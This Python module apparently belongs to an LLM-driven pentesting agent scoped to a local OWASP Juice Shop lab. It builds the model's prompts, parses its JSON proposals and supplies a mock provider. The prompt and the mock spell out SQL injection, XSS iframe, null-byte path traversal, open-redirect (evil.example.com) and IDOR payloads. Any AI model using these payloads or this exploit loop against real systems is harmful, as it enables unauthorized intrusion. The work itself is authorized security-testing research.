import json
import os
import re
import time
from abc import ABC, abstractmethod
from typing import Any, Dict, List, Optional
from urllib.parse import parse_qsl, urlparse, urlunparse
from openai import OpenAI

from contracts.schemas import (
    ActionProposal,
    ActionType,
    EvidenceRecord,
    FindingTag,
    GateVerdict,
    VulnClass,
)


# base interface for whatever LLM provider we use (Groq, local Ollama, Colab tunnel, or test mock)
class ILLMProvider(ABC):
    # takes current evidence store records + recent gate rejections and returns the next proposal
    @abstractmethod
    def generate_proposal(
        self,
        context_evidence: List[EvidenceRecord],
        rejection_history: Optional[List[GateVerdict]] = None,
    ) -> ActionProposal:
        pass


"""
Builds the system instructions and formats the current Evidence Store state
plus any Gate rejection messages into the prompt sent to the model.
"""
class ReasoningPromptBuilder:
    # static system prompt with sandbox scope, CWE tag rules, known attack surface, and required JSON format
    @staticmethod
    def build_system_prompt() -> str:
        return (
            "You are the reasoning module of SentinelGate, an autonomous web pentesting agent "
            "testing an authorized OWASP Juice Shop instance at http://localhost:3000.\n\n"
            "KNOWN TARGET ATTACK SURFACE (use exact parameter names):\n"
            "- GET http://localhost:3000/rest/products/search with parameter='q' (SQLI / XSS vector)\n"
            "- GET http://localhost:3000/ftp with parameter='' (PATH_TRAVERSAL directory listing vector)\n"
            "- GET http://localhost:3000/redirect with parameter='to' (OPEN_REDIRECT vector, e.g. payload='https://github.com/juice-shop/juice-shop' for recon)\n"
            "- GET http://localhost:3000/api/Products/1 with parameter='' (IDOR object vector; exploit sibling /api/Products/2)\n"
            "- GET http://localhost:3000/rest/track-order with parameter='id' (XSS reflection vector, e.g. payload='<b>probe</b>' for recon)\n\n"
            "RULES:\n"
            "1. Every action you propose is checked by a strict 5-stage Verification Gate before execution.\n"
            "2. You can ONLY propose 'EXPLOIT' if the Evidence Store already has a record on that "
            "matching endpoint and parameter with the required finding tag:\n"
            "   - SQLI: SQL_ERROR_DETECTED or RESPONSE_LENGTH_ANOMALY (set vuln_class='SQLI')\n"
            "   - XSS: PARAM_REFLECTED_UNESCAPED (set vuln_class='XSS')\n"
            "   - IDOR: OBJECT_ID_ACCESSIBLE with HTTP 200 (set vuln_class='IDOR', target sibling ID like /api/Products/2 with payload='2')\n"
            "   - PATH_TRAVERSAL: DIRECTORY_LISTING_EXPOSED (set vuln_class='PATH_TRAVERSAL', e.g. target_url='http://localhost:3000/ftp/package.json.bak%2500.md', parameter='', payload='%2500')\n"
            "   - OPEN_REDIRECT: REDIRECT_PARAM_CONTROLLABLE (set vuln_class='OPEN_REDIRECT', parameter='to', payload='https://evil.example.com')\n"
            "3. If no evidence exists yet for a target endpoint, propose a 'RECON' probe first (with vuln_class='NONE' and cited_evidence_ids=[]).\n"
            "4. Once an endpoint has been exploited, pivot to a new unexplored endpoint from the attack surface list.\n"
            "5. NEVER repeat a (target_url, parameter, payload) combination that is already in the Evidence Store or Recent Gate Rejections.\n"
            "6. Never use destructive SQL/OS payloads (DROP, TRUNCATE, DELETE, ALTER, rm, etc.).\n\n"
            "Output ONLY valid JSON matching this structure:\n"
            "{\n"
            '  "proposal_id": "prop-001",\n'
            '  "action_type": "RECON" | "EXPLOIT",\n'
            '  "vuln_class": "NONE" | "SQLI" | "XSS" | "IDOR" | "PATH_TRAVERSAL" | "OPEN_REDIRECT",\n'
            '  "target_url": "http://localhost:3000/...",\n'
            '  "http_method": "GET" | "POST",\n'
            '  "parameter": "...",\n'
            '  "payload": "...",\n'
            '  "cited_evidence_ids": ["ev-..."],\n'
            '  "reasoning_note": "..."\n'
            "}"
        )

    # builds the user prompt from live store records, recent failed gate verdicts, and tactical next-step hints
    @staticmethod
    def build_user_prompt(
        context_evidence: List[EvidenceRecord],
        rejection_history: Optional[List[GateVerdict]] = None,
    ) -> str:
        next_turn_num = len(context_evidence) + 1
        # 1) format current evidence store records
        if not context_evidence:
            evidence_block = (
                "Evidence Store is currently empty. Start with a RECON request "
                "(for example: GET http://localhost:3000/rest/products/search with parameter='q' and payload=\"apple'\")."
            )
        else:
            lines = [
                f"- [{rec.evidence_id}] {rec.http_method} {rec.endpoint} "
                f"(param='{rec.parameter}', payload='{rec.payload_sent}') -> "
                f"HTTP {rec.status_code} | Tags={[t.value for t in rec.tags]} | "
                f"Snippet: {rec.response_snippet[:120]}"
                for rec in context_evidence
            ]
            evidence_block = "\n".join(lines)

        # 2) format recent gate rejections so the model doesn't keep making the same mistake
        rejection_block = "None."
        if rejection_history:
            rejected = [v for v in rejection_history if not v.approved]
            if rejected:
                rejection_block = "\n".join(
                    f"- {v.proposal_id} rejected by {v.failed_stage}: {v.reason}"
                    for v in rejected[-5:]
                )

        # 3) build tactical guidance so the LLM knows which tags are ready to exploit or which endpoints are unexplored
        guidance_lines = [f"Use unique proposal_id 'prop-{next_turn_num:03d}'."]
        used_combos = [
            f"{r.http_method} {r.endpoint} (param='{r.parameter}', payload='{r.payload_sent}')"
            for r in context_evidence
        ]
        if used_combos:
            guidance_lines.append(
                "Already executed (DO NOT repeat these exact payloads): " + "; ".join(used_combos[-8:])
            )
        tested_endpoints = {r.endpoint.rstrip("/") or "/" for r in context_evidence}
        all_scope_endpoints = ["/rest/products/search", "/ftp", "/redirect", "/api/Products/1", "/rest/track-order"]
        unexplored = [ep for ep in all_scope_endpoints if ep not in tested_endpoints]
        if unexplored and len(context_evidence) >= 2:
            guidance_lines.append(
                "Unexplored scope endpoints remaining to test: " + ", ".join(unexplored)
            )
        guidance_lines.append(
            "Only propose supported vuln_class values (NONE, SQLI, XSS, IDOR, PATH_TRAVERSAL, OPEN_REDIRECT). "
            "Other classes (SSRF, XXE, CSRF, RCE, etc.) are out of policy and rejected by Stage 5."
        )

        return (
            f"=== EVIDENCE STORE ===\n{evidence_block}\n\n"
            f"=== RECENT GATE REJECTIONS ===\n{rejection_block}\n\n"
            f"=== TACTICAL GUIDANCE ===\n" + "\n".join(guidance_lines) + "\n\n"
            "Propose the next action as JSON."
        )


# Helper to clean raw LLM output and turn the JSON into an ActionProposal object
class JSONProposalParser:
    # models sometimes wrap JSON in ```json ... ``` blocks even when told not to
    _FENCE_REGEX = re.compile(r"```(?:json)?\s*(\{.*?\})\s*```", re.DOTALL)

    # Map common LLM vulnerability class variations to canonical VulnClass enums
    _VULN_ALIASES: Dict[str, VulnClass] = {
        "NONE": VulnClass.NONE,
        "N/A": VulnClass.NONE,
        "RECON": VulnClass.NONE,
        "SQLI": VulnClass.SQLI,
        "SQL_INJECTION": VulnClass.SQLI,
        "SQL-INJECTION": VulnClass.SQLI,
        "SQL": VulnClass.SQLI,
        "NOSQLI": VulnClass.SQLI,
        "CWE-89": VulnClass.SQLI,
        "CWE_89": VulnClass.SQLI,
        "XSS": VulnClass.XSS,
        "CROSS_SITE_SCRIPTING": VulnClass.XSS,
        "CROSS-SITE-SCRIPTING": VulnClass.XSS,
        "REFLECTED_XSS": VulnClass.XSS,
        "STORED_XSS": VulnClass.XSS,
        "DOM_XSS": VulnClass.XSS,
        "CWE-79": VulnClass.XSS,
        "CWE_79": VulnClass.XSS,
        "IDOR": VulnClass.IDOR,
        "BOLA": VulnClass.IDOR,
        "INSECURE_DIRECT_OBJECT_REFERENCE": VulnClass.IDOR,
        "BROKEN_OBJECT_LEVEL_AUTHORIZATION": VulnClass.IDOR,
        "CWE-639": VulnClass.IDOR,
        "CWE_639": VulnClass.IDOR,
        "PATH_TRAVERSAL": VulnClass.PATH_TRAVERSAL,
        "PATH-TRAVERSAL": VulnClass.PATH_TRAVERSAL,
        "DIRECTORY_TRAVERSAL": VulnClass.PATH_TRAVERSAL,
        "LFI": VulnClass.PATH_TRAVERSAL,
        "TRAVERSAL": VulnClass.PATH_TRAVERSAL,
        "CWE-22": VulnClass.PATH_TRAVERSAL,
        "CWE_22": VulnClass.PATH_TRAVERSAL,
        "OPEN_REDIRECT": VulnClass.OPEN_REDIRECT,
        "OPEN-REDIRECT": VulnClass.OPEN_REDIRECT,
        "REDIRECT": VulnClass.OPEN_REDIRECT,
        "UNVALIDATED_REDIRECT": VulnClass.OPEN_REDIRECT,
        "CWE-601": VulnClass.OPEN_REDIRECT,
        "CWE_601": VulnClass.OPEN_REDIRECT,
    }

    @classmethod
    def normalize_vuln_class(cls, raw_val: Any) -> VulnClass:
        if isinstance(raw_val, VulnClass):
            return raw_val
        key = str(raw_val or "NONE").strip().upper().replace(" ", "_")
        if key in VulnClass.__members__:
            return VulnClass(key)
        return cls._VULN_ALIASES.get(key, VulnClass.NONE)

    # strip markdown fences or extra prose, parse json, and construct the ActionProposal
    @classmethod
    def parse(cls, raw_content: str) -> ActionProposal:
        cleaned = raw_content.strip()
        fence_match = cls._FENCE_REGEX.search(cleaned)
        if fence_match:
            cleaned = fence_match.group(1)
        elif not cleaned.startswith("{"):
            start = cleaned.find("{")
            end = cleaned.rfind("}")
            if start != -1 and end != -1 and end > start:
                cleaned = cleaned[start : end + 1]

        data: Dict[str, Any] = json.loads(cleaned)

        # convert string fields to contract enums (with alias normalization)
        action_raw = str(data.get("action_type", "RECON")).strip().upper()
        action_type = ActionType(action_raw) if action_raw in ActionType.__members__ else ActionType.RECON

        vuln_raw = data.get("vuln_class") or data.get("vulnerability_class") or "NONE"
        vuln_class = cls.normalize_vuln_class(vuln_raw)

        # normalize target_url and extract inline query params if parameter/payload were omitted
        raw_url = str(
            data.get("target_url")
            or data.get("target_endpoint")
            or data.get("url")
            or data.get("endpoint")
            or "http://localhost:3000/rest/products/search"
        ).strip()
        if raw_url.startswith("/"):
            raw_url = f"http://localhost:3000{raw_url}"
        elif raw_url.startswith(("localhost:", "127.0.0.1:", "target-app:", "juice-shop:")):
            raw_url = f"http://{raw_url}"

        parameter = str(
            data.get("parameter")
            or data.get("target_parameter")
            or data.get("param")
            or ""
        ).strip()
        payload_val = data.get("payload", "")
        payload = payload_val if isinstance(payload_val, dict) else str(payload_val or "")

        parsed_url = urlparse(raw_url)
        if parsed_url.query:
            query_pairs = parse_qsl(parsed_url.query, keep_blank_values=True)
            if query_pairs:
                first_k, first_v = query_pairs[0]
                if not parameter:
                    parameter = first_k
                if not payload:
                    payload = first_v
                # strip query string from target_url so parameter isn't duplicated
                raw_url = urlunparse(parsed_url._replace(query=""))

        # make sure cited_evidence_ids is a list even if the model returned a single string
        cited = data.get("cited_evidence_ids") or data.get("evidence_ids") or []
        if not isinstance(cited, list):
            cited = [str(cited)]

        reasoning_note = str(
            data.get("reasoning_note") or data.get("rationale") or ""
        )
        raw_vuln_key = str(vuln_raw or "NONE").strip().upper().replace(" ", "_")
        if (
            raw_vuln_key
            and raw_vuln_key not in VulnClass.__members__
            and raw_vuln_key not in cls._VULN_ALIASES
        ):
            reasoning_note = f"[UNSUPPORTED_VULN_CLASS: {raw_vuln_key} -> NONE] {reasoning_note}".strip()

        return ActionProposal(
            proposal_id=str(data.get("proposal_id") or data.get("action_id") or f"prop-{int(time.time() * 1000) % 100000}"),
            action_type=action_type,
            vuln_class=vuln_class,
            target_url=raw_url,
            http_method=str(data.get("http_method") or data.get("method") or "GET").upper(),
            parameter=parameter,
            payload=payload,
            cited_evidence_ids=[str(cid) for cid in cited if cid],
            reasoning_note=reasoning_note,
        )


# Generic adapter that works with any OpenAI-compatible API endpoint
class OpenAICompatibleAdapter(ILLMProvider):
    def __init__(
        self,
        base_url: Optional[str] = None,
        api_key: Optional[str] = None,
        model: Optional[str] = None,
        timeout_seconds: float = 15.0,
    ):
        self.base_url = base_url or os.getenv("LLM_BASE_URL") or os.getenv("OPENAI_BASE_URL", "https://api.groq.com/openai/v1")
        self.api_key = api_key or os.getenv("LLM_API_KEY") or os.getenv("OPENAI_API_KEY", "ollama-local-key")
        self.model = model or os.getenv("LLM_MODEL", "openai/gpt-oss-120b")
        self.timeout_seconds = timeout_seconds

        self.client = OpenAI(
            base_url=self.base_url,
            api_key=self.api_key,
            timeout=self.timeout_seconds,
        )

    def generate_proposal(
        self,
        context_evidence: List[EvidenceRecord],
        rejection_history: Optional[List[GateVerdict]] = None,
    ) -> ActionProposal:
        system_prompt = ReasoningPromptBuilder.build_system_prompt()
        user_prompt = ReasoningPromptBuilder.build_user_prompt(
            context_evidence, rejection_history
        )

        response = self.client.chat.completions.create(
            model=self.model,
            messages=[
                {"role": "system", "content": system_prompt},
                {"role": "user", "content": user_prompt},
            ],
            response_format={"type": "json_object"},
            temperature=0.1,
        )
        raw_text = response.choices[0].message.content or "{}"
        return JSONProposalParser.parse(raw_text)


# Convenience subclass pre-configured specifically for Groq Cloud
class GroqLLMAdapter(OpenAICompatibleAdapter):
    def __init__(
        self,
        api_key: Optional[str] = None,
        model: Optional[str] = None,
        timeout_seconds: float = 12.0,
    ):
        resolved_key = api_key or os.getenv("LLM_API_KEY") or os.getenv("OPENAI_API_KEY")
        if not resolved_key:
            raise ValueError("Missing LLM_API_KEY or OPENAI_API_KEY environment variable for Groq.")
        resolved_model = model or os.getenv("LLM_MODEL", "openai/gpt-oss-120b")
        base_url = os.getenv("LLM_BASE_URL") or os.getenv("OPENAI_BASE_URL", "https://api.groq.com/openai/v1")
        super().__init__(
            base_url=base_url,
            api_key=resolved_key,
            model=resolved_model,
            timeout_seconds=timeout_seconds,
        )


# Custom exception raised when the circuit breaker is open and blocking API calls
class CircuitBreakerOpenError(RuntimeError):
    pass


class CircuitBreakerLLMDecorator(ILLMProvider):
    def __init__(
        self,
        wrapped_provider: ILLMProvider,
        failure_threshold: int = 3,
        recovery_timeout_sec: float = 30.0,
        max_retries_per_call: int = 2,
        backoff_base_sec: float = 0.05,
    ):
        self._wrapped = wrapped_provider
        self.failure_threshold = failure_threshold
        self.recovery_timeout_sec = recovery_timeout_sec
        self.max_retries_per_call = max_retries_per_call
        self.backoff_base_sec = backoff_base_sec

        self._state = "CLOSED"
        self._consecutive_failures = 0
        self._last_failure_time = 0.0

    @property
    def state(self) -> str:
        if self._state == "OPEN":
            if (time.time() - self._last_failure_time) >= self.recovery_timeout_sec:
                self._state = "HALF_OPEN"
        return self._state

    def generate_proposal(
        self,
        context_evidence: List[EvidenceRecord],
        rejection_history: Optional[List[GateVerdict]] = None,
    ) -> ActionProposal:
        current_state = self.state
        if current_state == "OPEN":
            raise CircuitBreakerOpenError(
                f"LLM circuit breaker is OPEN after {self._consecutive_failures} consecutive failures."
            )

        last_err: Optional[Exception] = None
        for attempt in range(self.max_retries_per_call + 1):
            try:
                proposal = self._wrapped.generate_proposal(
                    context_evidence, rejection_history
                )
                self._reset_breaker()
                return proposal
            except Exception as err:
                last_err = err
                if attempt < self.max_retries_per_call and self.backoff_base_sec > 0:
                    time.sleep(self.backoff_base_sec * (2 ** attempt))

        self._record_failure()
        raise RuntimeError(
            f"LLM provider failed after {self.max_retries_per_call + 1} attempts: {last_err}"
        ) from last_err

    def _reset_breaker(self) -> None:
        self._consecutive_failures = 0
        self._state = "CLOSED"

    def _record_failure(self) -> None:
        self._consecutive_failures += 1
        self._last_failure_time = time.time()
        if self._consecutive_failures >= self.failure_threshold:
            self._state = "OPEN"


# Offline mock provider used for unit tests (pytest) and deterministic local dry-runs.
# Reacts to all 5 vulnerability tags in the Evidence Store and pivots across endpoints.
class DeterministicMockLLMProvider(ILLMProvider):
    def __init__(self, scripted_proposals: Optional[List[ActionProposal]] = None):
        self._scripted = list(scripted_proposals) if scripted_proposals else []
        self._step_counter = 0

    def generate_proposal(
        self,
        context_evidence: List[EvidenceRecord],
        rejection_history: Optional[List[GateVerdict]] = None,
    ) -> ActionProposal:
        self._step_counter += 1

        if self._scripted:
            return self._scripted.pop(0)

        if not context_evidence:
            return ActionProposal(
                proposal_id=f"mock-recon-{self._step_counter:03d}",
                action_type=ActionType.RECON,
                vuln_class=VulnClass.NONE,
                target_url="http://localhost:3000/rest/products/search",
                http_method="GET",
                parameter="q",
                payload="apple'",
                cited_evidence_ids=[],
                reasoning_note="Initial recon probe on search parameter q.",
            )

        # Check latest evidence record first for an immediate exploit opportunity
        latest = context_evidence[-1]
        executed_fps = {
            (r.endpoint.rstrip("/") or "/", r.parameter, r.payload_sent)
            for r in context_evidence
        }

        if (
            FindingTag.SQL_ERROR_DETECTED in latest.tags
            or FindingTag.RESPONSE_LENGTH_ANOMALY in latest.tags
        ) and (latest.endpoint, latest.parameter, "' OR 1=1--") not in executed_fps:
            return ActionProposal(
                proposal_id=f"mock-sqli-{self._step_counter:03d}",
                action_type=ActionType.EXPLOIT,
                vuln_class=VulnClass.SQLI,
                target_url=f"http://localhost:3000{latest.endpoint}",
                http_method=latest.http_method,
                parameter=latest.parameter,
                payload="' OR 1=1--",
                cited_evidence_ids=[latest.evidence_id],
                reasoning_note="Exploiting SQL error detected during recon.",
            )

        if (
            FindingTag.PARAM_REFLECTED_UNESCAPED in latest.tags
            and (latest.endpoint, latest.parameter, "<iframe src=\"javascript:alert('xss')\">") not in executed_fps
        ):
            return ActionProposal(
                proposal_id=f"mock-xss-{self._step_counter:03d}",
                action_type=ActionType.EXPLOIT,
                vuln_class=VulnClass.XSS,
                target_url=f"http://localhost:3000{latest.endpoint}",
                http_method=latest.http_method,
                parameter=latest.parameter,
                payload="<iframe src=\"javascript:alert('xss')\">",
                cited_evidence_ids=[latest.evidence_id],
                reasoning_note="Testing reflected XSS on unescaped parameter.",
            )

        if (
            FindingTag.DIRECTORY_LISTING_EXPOSED in latest.tags
            and ("/ftp/package.json.bak%2500.md", "", "%2500") not in executed_fps
        ):
            return ActionProposal(
                proposal_id=f"mock-traversal-{self._step_counter:03d}",
                action_type=ActionType.EXPLOIT,
                vuln_class=VulnClass.PATH_TRAVERSAL,
                target_url="http://localhost:3000/ftp/package.json.bak%2500.md",
                http_method="GET",
                parameter="",
                payload="%2500",
                cited_evidence_ids=[latest.evidence_id],
                reasoning_note="Exploiting exposed /ftp directory with null-byte bypass.",
            )

        if (
            FindingTag.REDIRECT_PARAM_CONTROLLABLE in latest.tags
            and (latest.endpoint, "to", "https://evil.example.com") not in executed_fps
        ):
            return ActionProposal(
                proposal_id=f"mock-redirect-{self._step_counter:03d}",
                action_type=ActionType.EXPLOIT,
                vuln_class=VulnClass.OPEN_REDIRECT,
                target_url=f"http://localhost:3000{latest.endpoint}",
                http_method="GET",
                parameter=latest.parameter or "to",
                payload="https://evil.example.com",
                cited_evidence_ids=[latest.evidence_id],
                reasoning_note="Exploiting controllable redirect parameter.",
            )

        if (
            FindingTag.OBJECT_ID_ACCESSIBLE in latest.tags
            and latest.status_code == 200
            and ("/api/Products/2", "", "2") not in executed_fps
        ):
            base_parent = latest.endpoint.rsplit("/", 1)[0]
            return ActionProposal(
                proposal_id=f"mock-idor-{self._step_counter:03d}",
                action_type=ActionType.EXPLOIT,
                vuln_class=VulnClass.IDOR,
                target_url=f"http://localhost:3000{base_parent}/2",
                http_method="GET",
                parameter="",
                payload="2",
                cited_evidence_ids=[latest.evidence_id],
                reasoning_note="Testing horizontal IDOR access on sibling object ID 2.",
            )

        # Otherwise pivot through unexplored recon targets
        recon_candidates = [
            ("http://localhost:3000/ftp", "/ftp", "", "", "Checking /ftp directory listing."),
            ("http://localhost:3000/redirect", "/redirect", "to", "https://github.com/juice-shop/juice-shop", "Probing /redirect parameter to."),
            ("http://localhost:3000/api/Products/1", "/api/Products/1", "", "", "Probing object endpoint /api/Products/1 for IDOR baseline."),
            ("http://localhost:3000/rest/track-order", "/rest/track-order", "id", "<b>probe</b>", "Probing track-order parameter id for unescaped reflection."),
        ]
        for full_url, path, param, pay, note in recon_candidates:
            if (path, param, pay) not in executed_fps:
                return ActionProposal(
                    proposal_id=f"mock-recon-{self._step_counter:03d}",
                    action_type=ActionType.RECON,
                    vuln_class=VulnClass.NONE,
                    target_url=full_url,
                    http_method="GET",
                    parameter=param,
                    payload=pay,
                    cited_evidence_ids=[],
                    reasoning_note=note,
                )

        return ActionProposal(
            proposal_id=f"mock-recon-{self._step_counter:03d}",
            action_type=ActionType.RECON,
            vuln_class=VulnClass.NONE,
            target_url="http://localhost:3000/ftp",
            http_method="GET",
            parameter="",
            payload="",
            cited_evidence_ids=[],
            reasoning_note="Checking /ftp directory listing.",
        )